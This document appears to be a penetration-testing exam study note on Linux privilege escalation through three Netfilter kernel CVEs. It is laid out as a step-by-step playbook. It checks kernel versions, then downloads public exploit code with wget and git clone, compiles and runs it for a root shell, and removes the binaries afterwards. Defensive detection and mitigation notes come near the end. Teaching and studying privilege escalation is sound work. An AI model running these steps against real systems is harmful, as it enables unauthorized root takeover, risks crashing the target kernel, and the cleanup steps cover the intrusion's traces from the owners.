# Netfilter Kernel Exploits — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** The Linux kernel version falls within a vulnerable range for known Netfilter CVEs (e.g., 2.6–5.11, 5.4–5.6.10, or up to 6.3.1).
>
> **FLOW:** ENUMERATE KERNEL → MATCH CVE → CHECK DEPENDENCIES (gcc, libs) → COMPILE EXPLOIT → EXECUTE → VERIFY → REBOOT/CLEANUP
>
> **PRIMARY CHECKS:** `uname -r` → `which gcc` → `dpkg -l | grep libmnl`
>
> **GOAL:** Achieve `root` privileges via local kernel-level memory corruption, accepting a high risk of system instability or kernel panic.

---

## 🎯 OBJECTIVE

Exploit known vulnerabilities in the Linux Netfilter subsystem (e.g., CVE-2021-22555, CVE-2022-25636, CVE-2023-32233) to execute arbitrary code in kernel space and escalate privileges to `root`. These exploits target memory corruption flaws (heap out-of-bounds, use-after-free) and carry a significant risk of kernel panic, system corruption, or forced reboot.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Quick kernel vulnerability check
uname -r | grep -qE "^(2\.|3\.|4\.|5\.[0-9]|5\.1[01])\." && echo "[!] CVE-2021-22555 VULNERABLE"
uname -r | grep -qE "^5\.[456]\." && echo "[!] CVE-2022-25636 VULNERABLE"  
uname -r | grep -qE "^[1-5]\.|^6\.[0-3]\." && echo "[!] CVE-2023-32233 VULNERABLE"

# Check for compilation capabilities and dependencies
which gcc && echo "[+] GCC available"
dpkg -l | grep -E "(libmnl-dev|libnftnl-dev)" | head -2
```

## Manual

### Kernel Version Analysis

```bash
# Get exact kernel version
uname -r
uname -a

# Check if netfilter modules are loaded
lsmod | grep -i netfilter
iptables -L 2>/dev/null | head -5
```

> [!CHECK]  
> **Vulnerable Ranges:**
> - **CVE-2021-22555:** Linux kernels 2.6 – 5.11 (Heap Out-of-Bounds)
> - **CVE-2022-25636:** Linux kernels 5.4 – 5.6.10 (Heap Out-of-Bounds Write)
> - **CVE-2023-32233:** Linux kernels up to 6.3.1 (Use-After-Free in nf_tables)
> 
> **Prerequisites for Exploitation:**
> - `gcc` or `make` installed on the target.
> - For newer exploits: `libmnl` and `libnftnl` development headers.
> - **Warning:** Kernel exploits are inherently unstable. 

---

# 🧭 02 — DECISION TREE

```text
                     KERNEL VERSION IDENTIFIED
                          │
                          ▼
                 Match version to known Netfilter CVE?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Check build tools   Move to other 
              (gcc, libmnl)       vectors (SUID, Cron)
                    │
                    ▼
              Select Exploit based on stability:
              ├── CVE-2021-22555 (Safest, widest range)
              ├── CVE-2023-32233 (Newer kernels, requires libs)
              └── CVE-2022-25636 (LAST RESORT: High corruption risk)
                    │
                    ▼
              Compile & Execute Exploit
                    │
                    ▼
                  ROOT 
           (or Kernel Panic 🪦)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — CVE-2021-22555 (Heap Out-of-Bounds)

> [!WHEN]  
> Kernel is between 2.6 and 5.11. This is generally the most stable and widely applicable Netfilter exploit.

### CHECK

```bash
uname -r | grep -qE "^(2\.|3\.|4\.|5\.[0-9]|5\.1[01])\." && echo "VULNERABLE"
which gcc
```

### EXPLOIT

```bash
# 1. Download the exploit (Google Project Zero)
wget https://raw.githubusercontent.com/google/security-research/master/pocs/linux/cve-2021-22555/exploit.c

# 2. Compile as 32-bit static binary
gcc -m32 -static exploit.c -o exploit

# 3. Execute for root shell
./exploit
```

### VERIFY

```bash
id
# Expected: uid=0(root) gid=0(root) groups=0(root)
```

---

## Attack Vector 2 — CVE-2023-32233 (Use-After-Free)

> [!WHEN]  
> Kernel is up to 6.3.1. Targets anonymous sets Use-After-Free in `nf_tables`. Requires specific development libraries.

### CHECK

```bash
uname -r | grep -qE "^[1-5]\.|^6\.[0-3]\." && echo "VULNERABLE"
dpkg -l | grep -E "libmnl|libnftnl"
```

### EXPLOIT

```bash
# 1. Clone the exploit repository
git clone https://github.com/Liuk3r/CVE-2023-32233.git
cd CVE-2023-32233

# 2. Compile with required libraries
gcc -Wall -o exploit exploit.c -lmnl -lnftnl

# 3. Execute for root shell
./exploit
```

### VERIFY

```bash
id
# Expected: uid=0(root) gid=0(root) groups=0(root)
```

---

## Attack Vector 3 — CVE-2022-25636 (Heap Out-of-Bounds Write)

> [!WHEN]  
> Kernel is between 5.4 and 5.6.10, and other vectors have failed. 

> [!WARNING]  
> **EXTREME CAUTION:** This exploit has a high probability of corrupting the kernel, causing a kernel panic, and requiring a hard reboot. Do not use on production systems without explicit authorization.

### CHECK

```bash
uname -r | grep -qE "^5\.[456]\." && echo "VULNERABLE (HIGH RISK)"
```

### EXPLOIT

```bash
# 1. Clone the exploit repository
git clone https://github.com/Bonfee/CVE-2022-25636.git
cd CVE-2022-25636

# 2. Compile and execute
make
./exploit
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
id
whoami
cat /root/root.txt  # If applicable
```

> [!SUCCESS]  
> Confirm that the security context actually changed to `root` (uid=0). If the shell is unstable or commands hang, the kernel may be partially corrupted.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Kernel exploits modify kernel memory state. True "cleanup" of the exploit's memory artifacts is often impossible without a reboot. Focus on removing the exploit binaries.

### Remove Exploit Artifacts

```bash
# Remove compiled binaries and source code
rm -f /tmp/exploit /tmp/exploit.c
rm -rf /tmp/CVE-2023-32233 /tmp/CVE-2022-25636
```

### System Recovery

```bash
# If the system becomes unstable post-exploitation, a reboot is the only 
# reliable way to clear corrupted kernel state and restore normal netfilter operation.
sudo reboot
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
NETFILTER KERNEL EXPLOITS
│
├── Kernel version 2.6 – 5.11?
│      └── YES → CVE-2021-22555 (gcc -m32 -static) → Safest bet
│
├── Kernel version up to 6.3.1?
│      └── YES → CVE-2023-32233 (requires libmnl/libnftnl)
│
├── Kernel version 5.4 – 5.6.10?
│      └── YES → CVE-2022-25636 → LAST RESORT (High crash risk)
│
├── Missing gcc or libraries?
│      └── YES → Cannot compile locally → Look for alternative vectors
│
└── Exploit executed?
       └── YES → Verify root → Delete binaries → Reboot if unstable
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check kernel version|`uname -r`|
|Check CVE-2021-22555|`uname -r \| grep -qE "^(2\.|3\.|4\.|5\.[0-9]|5\.1[01])\."`|
|Check CVE-2023-32233|`uname -r \| grep -qE "^[1-5]\.|^6\.[0-3]\."`|
|Verify build tools|`which gcc && dpkg -l \| grep libmnl`|
|Compile CVE-2021-22555|`gcc -m32 -static exploit.c -o exploit`|
|Compile CVE-2023-32233|`gcc -Wall -o exploit exploit.c -lmnl -lnftnl`|
|Verify root access|`id`|
|Clean up binaries|`rm -f exploit exploit.c`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Netfilter Memory Corruption|Kernel logs (`dmesg`) showing netfilter crashes or OOPS|Update kernel to patched versions immediately|
|Exploit Compilation|Audit logs showing `gcc` execution by non-root users in `/tmp`|Restrict compilation tools on production; mount `/tmp` as `noexec`|
|Kernel State Manipulation|Unexpected privilege escalation without sudo/cron triggers|Enable KASLR, use grsecurity/PaX, restrict unprivileged user namespaces|
|Persistent Instability|Frequent kernel panics or unexpected reboots|Regular kernel patching cycles; monitor `apt list --upgradable`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "netfilter is running."**
> 
> The vulnerability is **an unpatched kernel containing a known memory corruption flaw in the networking stack, combined with the ability to compile and execute code locally.**

> [!TLDR]  
> **1. Check `uname -r` → 2. Match to CVE → 3. Verify `gcc` and libraries → 4. Compile & Execute → 5. Verify root → 6. Delete binaries → 7. Reboot if system is unstable.**

> [!WARNING]  
> **Kernel exploits are weapons of last resort.** They carry a high risk of crashing the target system (Kernel Panic). Always attempt user-space misconfigurations (SUID, Cron, Sudo) before resorting to kernel exploitation. Never run these against production systems without explicit, documented authorization.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

